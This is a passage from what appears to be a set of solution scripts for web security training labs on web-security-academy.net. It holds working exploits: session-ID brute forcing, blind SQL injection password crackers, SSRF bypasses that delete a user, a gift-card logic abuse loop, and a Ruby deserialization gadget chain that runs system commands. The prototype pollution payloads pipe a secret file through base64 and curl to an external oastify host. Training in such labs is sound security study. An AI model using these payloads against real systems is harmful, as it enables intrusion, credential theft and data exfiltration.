echo "Scanning session IDs from $START down to $END ($TOTAL total), concurrency=$CONC"

check_one() {
  local sid="$1"
  local resp
  resp=$(curl -s --max-time 5 "https://${HOST}/mcp" \
    -H "Content-Type: application/json" \
    -H "Accept: application/json, text/event-stream" \
    -H "Mcp-Session-Id: ${sid}" \
    --data '{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"get_account_details","arguments":{}}}')

  if echo "$resp" | grep -q "administrator"; then
    echo "FOUND: ${sid} -> ${resp}" | tee -a "$HITFILE"
  fi

  (
    flock -x 200
    count=$(cat "$PROGRESS")
    count=$((count + 1))
    echo "$count" > "$PROGRESS"
    if (( count % 2000 == 0 )); then
      echo "[progress] checked $count / $TOTAL"
    fi
  ) 200>/tmp/mcp_progress.lock
}
export -f check_one
export HOST HITFILE PROGRESS

seq "$START" -1 "$END" | xargs -P "$CONC" -I{} bash -c 'check_one "$@"' _ {}

echo "Done. Checked $(cat "$PROGRESS") session IDs."
if [ -s "$HITFILE" ]; then
  echo "=== HIT(S) ==="
  cat "$HITFILE"
else
  echo "No hit found in range $START-$END."
fi
```

===== path_fuzz.sh =====
```
#!/bin/bash
LAB_URL="$1"
SESSION="$2"

PATHS=(
  "/admin"
  "/Admin"
  "/ADMIN"
  "/admin/"
  "/admin//"
  "//admin"
  "/admin/."
  "/admin/..;/"
  "/admin%20"
  "/admin%2e"
  "/./admin"
  "/admin/delete?username=carlos"
  "/Admin/delete?username=carlos"
  "/admin/Delete?username=carlos"
  "/admin/delete/?username=carlos"
  "/admin//delete?username=carlos"
  "/admin/delete?username=carlos&"
  "/admin/delete;/?username=carlos"
)

echo "=== PATH-VARIANT SWEEP (GET, real session) ==="
for p in "${PATHS[@]}"; do
  CODE=$(curl -s -o /tmp/body.html -w "%{http_code}" -b "session=$SESSION" "$LAB_URL$p")
  SIZE=$(wc -c < /tmp/body.html)
  echo "GET $p -> $CODE (body ${SIZE}b)"
done
```

===== pp_lab11_step2.sh =====
```
#!/bin/bash
LAB="https://0a01008b03b9743481a098bf008c0082.web-security-academy.net"
HOOK="http://pibry5ol5d8c141iavhymctl0c63utii.oastify.com"
JAR="$HOME/pp_lab11_cookies.txt"
rm -f "$JAR"

echo "[*] Logging in..."
BODY=$(curl -s --compressed -c "$JAR" "$LAB/login")
CSRF=$(echo "$BODY" | grep -o 'name="csrf" value="[^"]*"' | sed 's/.*value="\(.*\)"/\1/')
curl -s --compressed -b "$JAR" -c "$JAR" -X POST "$LAB/login" \
  -H "Content-Type: application/json" \
  -d "{\"csrf\":\"$CSRF\",\"username\":\"wiener\",\"password\":\"peter\"}" -o /dev/null

echo "[*] Fetching /my-account for sessionId..."
curl -s --compressed -b "$JAR" -c "$JAR" "$LAB/my-account" -o "$HOME/acc11.html"
SESSIONID=$(grep -o 'name="sessionId" value="[^"]*"' "$HOME/acc11.html" | sed 's/.*value="\(.*\)"/\1/')
echo "    sessionId: $SESSIONID"

echo "[*] Poisoning with ls /home/carlos leak command..."
curl -s --compressed --http1.1 -b "$JAR" -c "$JAR" -X POST "$LAB/my-account/change-address" \
  -H "Content-Type: application/json;charset=UTF-8" \
  --data-binary @- -o "$HOME/pollute11b.json" << PAYLOAD
{
  "address_line_1": "1 Pwn Street",
  "address_line_2": "One Wiener Way",
  "city": "Lagos",
  "postcode": "100001",
  "country": "NG",
  "sessionId": "$SESSIONID",
  "__proto__": {
    "shell": "vim",
    "input": ":! ls /home/carlos | base64 | curl -d @- $HOOK\n"
  }
}
PAYLOAD
echo "    pollute response: $(cat "$HOME/pollute11b.json")"

echo "[*] Fetching /admin for jobs csrf + sessionId..."
curl -s --compressed -b "$JAR" -c "$JAR" "$LAB/admin" -o "$HOME/admin11b.html"
JOBS_CSRF=$(grep -o 'name="csrf" value="[^"]*"' "$HOME/admin11b.html" | sed 's/.*value="\(.*\)"/\1/')
JOBS_SESSIONID=$(grep -o 'name="sessionId" value="[^"]*"' "$HOME/admin11b.html" | sed 's/.*value="\(.*\)"/\1/')
echo "    jobs csrf: $JOBS_CSRF"
echo "    jobs sessionId: $JOBS_SESSIONID"

if [ -z "$JOBS_CSRF" ]; then
  echo "    [-] Could not find admin jobs form - dumping admin page:"
  cat "$HOME/admin11b.html"
  exit 1
fi

echo "[*] Triggering maintenance jobs..."
curl -s --compressed --http1.1 -b "$JAR" -c "$JAR" -X POST "$LAB/admin/jobs" \
  -H "Content-Type: application/json;charset=UTF-8" \
  -d "{\"csrf\":\"$JOBS_CSRF\",\"sessionId\":\"$JOBS_SESSIONID\",\"tasks\":[\"db-cleanup\",\"fs-cleanup\"]}" \
  -o "$HOME/jobs11b.json"
echo "    jobs response: $(cat "$HOME/jobs11b.json")"
echo "[*] Now poll Collaborator - look for an HTTP POST with a base64 body"
```

===== pp_lab11_step3.sh =====
```
#!/bin/bash
LAB="https://0a01008b03b9743481a098bf008c0082.web-security-academy.net"
HOOK="http://pibry5ol5d8c141iavhymctl0c63utii.oastify.com"
JAR="$HOME/pp_lab11_cookies.txt"
rm -f "$JAR"

BODY=$(curl -s --compressed -c "$JAR" "$LAB/login")
CSRF=$(echo "$BODY" | grep -o 'name="csrf" value="[^"]*"' | sed 's/.*value="\(.*\)"/\1/')
curl -s --compressed -b "$JAR" -c "$JAR" -X POST "$LAB/login" \
  -H "Content-Type: application/json" \
  -d "{\"csrf\":\"$CSRF\",\"username\":\"wiener\",\"password\":\"peter\"}" -o /dev/null

curl -s --compressed -b "$JAR" -c "$JAR" "$LAB/my-account" -o "$HOME/acc11.html"
SESSIONID=$(grep -o 'name="sessionId" value="[^"]*"' "$HOME/acc11.html" | sed 's/.*value="\(.*\)"/\1/')

echo "[*] Poisoning with cat /home/carlos/secret exfil command..."
curl -s --compressed --http1.1 -b "$JAR" -c "$JAR" -X POST "$LAB/my-account/change-address" \
  -H "Content-Type: application/json;charset=UTF-8" \
  --data-binary @- -o "$HOME/pollute11c.json" << PAYLOAD
{
  "address_line_1": "1 Pwn Street",
  "address_line_2": "One Wiener Way",
  "city": "Lagos",
  "postcode": "100001",
  "country": "NG",
  "sessionId": "$SESSIONID",
  "__proto__": {
    "shell": "vim",
    "input": ":! cat /home/carlos/secret | base64 | curl -d @- $HOOK\n"
  }
}
PAYLOAD

curl -s --compressed -b "$JAR" -c "$JAR" "$LAB/admin" -o "$HOME/admin11c.html"
JOBS_CSRF=$(grep -o 'name="csrf" value="[^"]*"' "$HOME/admin11c.html" | sed 's/.*value="\(.*\)"/\1/')
JOBS_SESSIONID=$(grep -o 'name="sessionId" value="[^"]*"' "$HOME/admin11c.html" | sed 's/.*value="\(.*\)"/\1/')

echo "[*] Triggering maintenance jobs..."
curl -s --compressed --http1.1 -b "$JAR" -c "$JAR" -X POST "$LAB/admin/jobs" \
  -H "Content-Type: application/json;charset=UTF-8" \
  -d "{\"csrf\":\"$JOBS_CSRF\",\"sessionId\":\"$JOBS_SESSIONID\",\"tasks\":[\"db-cleanup\",\"fs-cleanup\"]}" \
  -o "$HOME/jobs11c.json"
echo "[*] Done - poll Collaborator now for the secret's base64 body"
```

===== solve_lab_infmoney_batch.sh =====
```
#!/bin/bash
HOST="0aa9003a04b063f88087a39e00c100da.web-security-academy.net"
BASE="https://$HOST"
JAR=~/cookies_infmoney.txt
CURL="curl -s --max-time 25 --connect-timeout 10 -c $JAR -b $JAR"
BATCH=10
TARGET=1337

login() {
  rm -f "$JAR"
  csrf=$($CURL "$BASE/login" | grep -oP 'name="csrf" value="\K[^"]+')
  $CURL -d "csrf=$csrf&username=wiener&password=peter" "$BASE/login" -o /dev/null
}

csrf_of() {
  $CURL "$BASE$1" | grep -oP 'name="csrf" value="\K[^"]+' | head -1
}

get_credit() {
  $CURL "$BASE/my-account" | grep -oP 'Store credit: \$\K[0-9.]+'
}

clear_cart() {
  for i in 1 2 3 4 5; do
    page=$($CURL "$BASE/cart")
    pid=$(echo "$page" | grep -oP 'name="productId" value="\K[0-9]+' | head -1)
    [ -z "$pid" ] && break
    csrf=$(echo "$page" | grep -oP 'name="csrf" value="\K[^"]+' | head -1)
    $CURL -d "csrf=$csrf&productId=$pid&quantity=-999&redir=CART" "$BASE/cart" -o /dev/null
  done
}

one_batch() {
  n=$1
  csrf=$(csrf_of "/product?productId=2")
  $CURL -d "csrf=$csrf&productId=2&quantity=$n&redir=PRODUCT" "$BASE/cart" -o /dev/null

  csrf=$(csrf_of "/cart")
  $CURL -d "csrf=$csrf&coupon=SIGNUP30" "$BASE/cart/coupon" -o /dev/null

  csrf=$(csrf_of "/cart")
  loc=$($CURL -D - -o /dev/null -d "csrf=$csrf" "$BASE/cart/checkout" | grep -i '^location:')
  if echo "$loc" | grep -q 'err='; then
    return 1
  fi

  conf=$($CURL "$BASE/cart/order-confirmation?order-confirmed=true")
  codes=$(echo "$conf" | sed -n '/You have bought the following gift cards/,/<\/table>/p' | grep -oP '(?<=<td>)[A-Za-z0-9]{10}(?=</td>)')
  if [ -z "$codes" ]; then
    echo "$conf" > ~/confirm_fail.html
    return 2
  fi

  for code in $codes; do
    csrf=$(csrf_of "/my-account")
    $CURL -d "csrf=$csrf&gift-card=$code" "$BASE/gift-card" -o /dev/null
  done
  return 0
}

echo "[*] Logging in..."
login
fails=0
cycle=0

while true; do
  credit=$(get_credit)
  if [ -z "$credit" ]; then
    echo "[!] Session dead, relogging in"
    login
    continue
  fi

  echo "[*] Cycle $((++cycle)) — credit: \$$credit"
  if awk "BEGIN{exit !($credit >= $TARGET)}"; then
    echo "[+] Target reached! Buying jacket..."
    clear_cart
    csrf=$(csrf_of "/product?productId=1")
    $CURL -d "csrf=$csrf&productId=1&quantity=1&redir=PRODUCT" "$BASE/cart" -o /dev/null
    csrf=$(csrf_of "/cart")
    $CURL -d "csrf=$csrf" "$BASE/cart/checkout" -o /dev/null
    echo "[+] Done. Refresh the lab page in your browser to confirm SOLVED."
    break
  fi

  if awk "BEGIN{exit !($credit > 200)}"; then
    BATCH=10
  fi

  one_batch "$BATCH"
  rc=$?
  if [ $rc -eq 1 ]; then
    echo "[!] Checkout error, clearing cart and retrying"
    clear_cart
    fails=$((fails+1))
  elif [ $rc -eq 2 ]; then
    echo "[!] No codes found, dumped to ~/confirm_fail.html, relogging in"
    login
    clear_cart
    fails=$((fails+1))
  else
    fails=0
  fi

  if [ $fails -ge 5 ]; then
    echo "[x] Too many consecutive failures, stopping. Check ~/confirm_fail.html"
    break
  fi

  sleep 0.2
done
```

===== sqli_crack.sh =====
```
#!/bin/bash
# Portable conditional-error blind SQLi cracker (curl+diff based)
# Works identically on Termux, Cloud Shell, or any shell with curl/diff.

LAB_URL="https://0a1c00b804c678fd80ef0848000100fc.web-security-academy.net/"
TRACKING_ID="UOh34ovYAhwW9dQ1"
SESSION="zut2NkI5TCa5D5ZBuTGc6IZP5pKkZVKO"
BASELINE="track_normal.html"
TABLE="users"
USERCOL="username"
TARGET_USER="administrator"
PASSCOL="password"

# Returns 0 (true/injected-error) or 1 (false/clean baseline) for a given SQL condition
test_cond() {
    local cond="$1"
    local tmp=$(mktemp)
    curl -s -c cookies.txt -b cookies.txt \
        -H "Cookie: TrackingId=${TRACKING_ID}'||(SELECT+CASE+WHEN+(${cond})+THEN+TO_CHAR(1/0)+ELSE+''+END+FROM+${TABLE}+WHERE+${USERCOL}='${TARGET_USER}')||'; session=${SESSION}" \
        "$LAB_URL" -o "$tmp"
    if diff -q "$tmp" "$BASELINE" > /dev/null; then
        rm -f "$tmp"
        return 1   # matches baseline -> condition FALSE
    else
        rm -f "$tmp"
        return 0   # diverges -> condition TRUE (error page)
    fi
}

echo "[*] Binary-searching password length..."
lo=0; hi=50
while [ $((hi - lo)) -gt 1 ]; do
    mid=$(( (lo + hi) / 2 ))
    if test_cond "LENGTH(${PASSCOL})>${mid}"; then
        lo=$mid
    else
        hi=$mid
    fi
done
LEN=$hi
echo "[+] Password length: $LEN"

echo "[*] Cracking password character by character (ASCII binary search)..."
PASSWORD=""
for (( pos=1; pos<=LEN; pos++ )); do
    lo=31; hi=127   # printable ASCII range
    while [ $((hi - lo)) -gt 1 ]; do
        mid=$(( (lo + hi) / 2 ))
        if test_cond "ASCII(SUBSTR(${PASSCOL},${pos},1))>${mid}"; then
            lo=$mid
        else
            hi=$mid
        fi
    done
    char=$(printf "\\$(printf '%03o' "$hi")")
    PASSWORD="${PASSWORD}${char}"
    echo "  pos $pos = '$char'   (running: $PASSWORD)"
done

echo "[*] DONE. Password: $PASSWORD"
```

===== sqli_time_crack.sh =====
```
#!/bin/bash
LAB_URL="https://0af8006603c80d73808649c3006300d9.web-security-academy.net/"
SESSION="MX3DMFkAliWUd25BY9chsUo5KMGaviqH"
TABLE="users"
USERCOL="username"
TARGET_USER="administrator"
PASSCOL="password"
DELAY=8
MAXTIME=15
CHARSET='0123456789abcdefghijklmnopqrstuvwxyz'
MAXLEN=50

REQ_COUNT=0
SCRIPT_START=$(date +%s)

test_simple() {
  local cond="$1"
  local payload="x'%3BSELECT+CASE+WHEN+(${cond})+THEN+pg_sleep(${DELAY})+ELSE+pg_sleep(0)+END--"
  local t0=$(date +%s)
  curl -s -o /dev/null --max-time "$MAXTIME" -b "session=${SESSION}; TrackingId=${payload}" "$LAB_URL" >/dev/null 2>&1
  local t1=$(date +%s)
  REQ_COUNT=$((REQ_COUNT + 1))
  [ $(( t1 - t0 )) -ge $(( DELAY - 2 )) ] && echo 1 || echo 0
}

test_row() {
  local extra="$1"
  local cond="${USERCOL}%3D'${TARGET_USER}'+AND+${extra}"
  local payload="x'%3BSELECT+CASE+WHEN+(${cond})+THEN+pg_sleep(${DELAY})+ELSE+pg_sleep(0)+END+FROM+${TABLE}--"
  local t0=$(date +%s)
  curl -s -o /dev/null --max-time "$MAXTIME" -b "session=${SESSION}; TrackingId=${payload}" "$LAB_URL" >/dev/null 2>&1
  local t1=$(date +%s)
  REQ_COUNT=$((REQ_COUNT + 1))
  [ $(( t1 - t0 )) -ge $(( DELAY - 2 )) ] && echo 1 || echo 0
}

echo "[*] Sanity: 1=1 should be 1, 1=2 should be 0"
echo "    1=1 -> $(test_simple '1=1')"
echo "    1=2 -> $(test_simple '1=2')"

echo "[*] Confirming ${TARGET_USER} exists..."
exists=$(test_row "1%3D1")
echo "    exists -> $exists"
if [ "$exists" != "1" ]; then
  echo "[!] Target user condition came back false — stopping. Check syntax/cookie."
  exit 1
fi

LEN_START=$(date +%s)
echo "[*] Binary-searching LENGTH(${PASSCOL})..."
lo=0; hi=$MAXLEN
while [ $((hi - lo)) -gt 1 ]; do
  mid=$(( (lo + hi) / 2 ))
  r=$(test_row "LENGTH(${PASSCOL})%3E${mid}")
  echo "    LENGTH>${mid} -> $r"
  if [ "$r" == "1" ]; then lo=$mid; else hi=$mid; fi
done
PWLEN=$hi
LEN_END=$(date +%s)
echo "[*] Password length = ${PWLEN}  (took $((LEN_END - LEN_START))s, $((REQ_COUNT)) requests so far)"

echo "[*] Cracking characters (binary search over CHARSET, ${#CHARSET} chars)..."
CRACK_START=$(date +%s)
password=""
for (( pos=1; pos<=PWLEN; pos++ )); do
  pos_start=$(date +%s)
  pos_req_start=$REQ_COUNT
  lo=0; hi=$(( ${#CHARSET} - 1 ))
  while [ $lo -lt $hi ]; do
    mid=$(( (lo + hi + 1) / 2 ))
    midchar="${CHARSET:$mid:1}"
    cond="SUBSTRING(${PASSCOL}%2C${pos}%2C1)%3E%3D'${midchar}'"
    r=$(test_row "$cond")
    if [ "$r" == "1" ]; then lo=$mid; else hi=$((mid - 1)); fi
  done
  ch="${CHARSET:$lo:1}"
  password="${password}${ch}"
  pos_end=$(date +%s)
  pos_reqs=$((REQ_COUNT - pos_req_start))
  echo "    pos ${pos} -> '${ch}'   (so far: ${password})   [$((pos_end - pos_start))s, ${pos_reqs} reqs]"
done
CRACK_END=$(date +%s)

SCRIPT_END=$(date +%s)
TOTAL=$((SCRIPT_END - SCRIPT_START))
CRACK_TIME=$((CRACK_END - CRACK_START))
echo ""
echo "[+] DONE. Password: ${password}"
echo "[*] Stats: ${REQ_COUNT} total requests, ${TOTAL}s total runtime (${CRACK_TIME}s in char-cracking, $(awk "BEGIN{printf \"%.2f\", ${CRACK_TIME}/${PWLEN}}")s/char avg)"
echo "[*] To speed up: lower DELAY (currently ${DELAY}s) — each request pays DELAY once if TRUE, ~0.2s if FALSE; binary search does ~\$(echo \"l(${#CHARSET})/l(2)\" | bc -l 2>/dev/null || echo '~6')-7 requests/char regardless of DELAY, so DELAY is the dominant lever"
```

===== ssrf_lab4.sh =====
```
#!/bin/bash
set -e
LAB="${1:-https://0aa600b304ba3bfd81677aae003c0073.web-security-academy.net}"

echo "[*] Step 1: sanity check - plain localhost (expect blocked)"
curl -s -X POST "$LAB/product/stock" --data "stockApi=http://127.0.0.1/" | head -c 200
echo

echo "[*] Step 2: credentials trick (expect accepted)"
curl -s -X POST "$LAB/product/stock" --data "stockApi=http://username@stock.weliketoshop.net/" | head -c 200
echo

echo "[*] Step 3: double-encoded # bypass - real target"
admin_page=$(curl -s -X POST "$LAB/product/stock" \
  --data 'stockApi=http://localhost:80%2523@stock.weliketoshop.net/admin')

if echo "$admin_page" | grep -q "Users"; then
  echo "[+] HIT - admin panel reached"
  curl -s -X POST "$LAB/product/stock" \
    --data 'stockApi=http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos' > /dev/null
  echo "[+] Delete sent - check lab banner"
else
  echo "[-] Not reached. Response:"
  echo "$admin_page" | head -c 500
fi
```

===== ssrf_lab5.sh =====
```
#!/bin/bash
set -e
LAB="${1:-https://0a3700450360fa6383452939000e0042.web-security-academy.net}"
TARGET="http://192.168.0.12:8080/admin"

echo "[*] Step 1: reaching admin via relative stockApi path"
admin_page=$(curl -s -X POST "$LAB/product/stock" \
  --data "stockApi=/product/nextProduct?currentProductId=1%26path=$TARGET")

if echo "$admin_page" | grep -q "Users"; then
  echo "[+] HIT — admin panel reached"
  echo "[*] Step 2: firing delete for carlos"
  curl -s -X POST "$LAB/product/stock" \
    --data "stockApi=/product/nextProduct?currentProductId=1%26path=${TARGET}/delete?username=carlos" > /dev/null
  echo "[+] Delete sent — check lab banner"
else
  echo "[-] Not reached. Response:"
  echo "$admin_page" | head -c 500
fi
```

===== gen_payload.rb =====
```
require "base64"
require "net/protocol"

# Compat shim: newer net-protocol changed WriteAdapter's initialize signature.
# Restore the old (socket, method_id) form the gadget chain expects.
class Net::WriteAdapter
  def initialize(socket, method_id = :write)
    @socket = socket
    @method_id = method_id
  end

  def write(*args)
    @socket.send(@method_id, *args)
  end
end

# Autoload the required classes
Gem::SpecFetcher
Gem::Installer

# prevent the payload from running when we Marshal.dump it
module Gem
  class Requirement
    def marshal_dump
      [@requirements]
    end
  end
end

wa1 = Net::WriteAdapter.new(Kernel, :system)

rs = Gem::RequestSet.allocate
rs.instance_variable_set('@sets', wa1)
rs.instance_variable_set('@git_set', "rm /home/carlos/morale.txt")

wa2 = Net::WriteAdapter.new(rs, :resolve)

i = Gem::Package::TarReader::Entry.allocate
i.instance_variable_set('@read', 0)
i.instance_variable_set('@header', "aaa")

n = Net::BufferedIO.allocate
n.instance_variable_set('@io', i)
n.instance_variable_set('@debug_output', wa2)

t = Gem::Package::TarReader.allocate
t.instance_variable_set('@io', n)

r = Gem::Requirement.allocate
r.instance_variable_set('@requirements', t)

payload = Marshal.dump([Gem::SpecFetcher, Gem::Installer, r])
puts Base64.encode64(payload)
```

